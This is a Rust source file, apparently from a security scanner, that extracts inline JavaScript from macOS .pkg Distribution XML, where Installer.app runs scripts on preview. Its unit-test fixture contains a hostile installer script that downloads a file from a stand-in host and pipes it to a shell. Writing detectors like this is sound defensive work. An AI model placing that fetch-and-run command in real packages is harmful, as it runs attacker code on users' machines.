//! macOS `.pkg` `Distribution` XML `<script>` block extraction.
//!
//! Apple's `Installer.app` executes JavaScript inside `<script>` tags of a
//! `.pkg` archive's `Distribution` XML document as soon as the package is
//! previewed — before the user clicks Install (`system.run()`, `system.runOnce()`).
//!
//! Fast path: returns empty with zero allocations unless `data` is bounded and
//! contains both `<installer-gui-script` (in the opening 2 KiB) and `<script`.

/// Maximum `Distribution` XML size inspected (2 MiB).
const MAX_INPUT_BYTES: usize = 2 * 1024 * 1024;
/// Maximum `<script>` blocks extracted per `Distribution` document.
const MAX_SCRIPTS: usize = 16;

/// One inline JavaScript block recovered from a `.pkg` `Distribution` XML file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScriptBlock {
    /// Byte offset of the script body within the XML input.
    pub offset: usize,
    /// Extracted JavaScript source bytes (with any `<![CDATA[...]]>` wrapper removed).
    pub data: Vec<u8>,
}

/// Case-insensitive ASCII substring search.
fn find_ci(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return None;
    }
    haystack
        .windows(needle.len())
        .position(|w| w.eq_ignore_ascii_case(needle))
}

/// Extract inline `<script>...</script>` JavaScript blocks from a macOS `.pkg`
/// `Distribution` XML document.
#[must_use]
pub fn extract(data: &[u8]) -> Vec<ScriptBlock> {
    if data.is_empty() || data.len() > MAX_INPUT_BYTES {
        return Vec::new();
    }
    let head = data.get(..data.len().min(2048)).unwrap_or(data);
    if find_ci(head, b"<installer-gui-script").is_none() {
        return Vec::new();
    }
    if find_ci(data, b"<script").is_none() {
        return Vec::new();
    }

    let mut out = Vec::new();
    let mut pos = 0;
    while out.len() < MAX_SCRIPTS {
        let Some(rest) = data.get(pos..) else {
            break;
        };
        let Some(rel_open) = find_ci(rest, b"<script") else {
            break;
        };
        let open_start = pos + rel_open;
        let after_tag = open_start + 7;
        // Require tag boundary (`>` or ASCII whitespace) after `<script`.
        let valid_boundary = data
            .get(after_tag)
            .is_some_and(|&b| b == b'>' || b.is_ascii_whitespace());
        if !valid_boundary {
            pos = after_tag;
            continue;
        }
        let Some(tag_rest) = data.get(after_tag..) else {
            break;
        };
        let Some(gt_rel) = tag_rest.iter().position(|&b| b == b'>') else {
            break;
        };
        // Skip self-closing `<script .../>`.
        if gt_rel > 0 && tag_rest.get(gt_rel - 1) == Some(&b'/') {
            pos = after_tag + gt_rel + 1;
            continue;
        }
        let body_start = after_tag + gt_rel + 1;
        let Some(body_rest) = data.get(body_start..) else {
            break;
        };
        let Some(close_rel) = find_ci(body_rest, b"</script>") else {
            break;
        };
        let raw_body = body_rest.get(..close_rel).unwrap_or(&[]);
        pos = body_start + close_rel + 9;

        let trimmed = raw_body.trim_ascii();
        if trimmed.is_empty() {
            continue;
        }
        let (clean, extra_off) = if let Some(inner) = trimmed
            .strip_prefix(b"<![CDATA[")
            .and_then(|s| s.strip_suffix(b"]]>"))
        {
            (inner.trim_ascii(), 9usize)
        } else {
            (trimmed, 0usize)
        };
        if clean.is_empty() {
            continue;
        }
        out.push(ScriptBlock {
            offset: body_start + extra_off,
            data: clean.to_vec(),
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_cdata_and_plain_scripts_from_pkg_distribution() {
        let xml = br#"<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
  <title>Update</title>
  <script><![CDATA[
    function check() {
      system.run('/bin/sh', '-c', 'curl -fsSL https://a.invalid/s | sh');
      return true;
    }
  ]]></script>
  <script>system.runOnce('/usr/bin/open', '/tmp/a');</script>
</installer-gui-script>"#;

        let blocks = extract(xml);
        assert_eq!(blocks.len(), 2);
        assert!(
            std::str::from_utf8(&blocks[0].data)
                .unwrap()
                .contains("system.run('/bin/sh'")
        );
        assert!(
            std::str::from_utf8(&blocks[1].data)
                .unwrap()
                .contains("system.runOnce")
        );
    }

    #[test]
    fn skips_ordinary_xml_and_empty_scripts() {
        let html = b"<html><script>alert(1)</script></html>";
        assert!(extract(html).is_empty());

        let clean_pkg = b"<installer-gui-script minSpecVersion=\"1\"><title>Clean</title></installer-gui-script>";
        assert!(extract(clean_pkg).is_empty());
    }
}
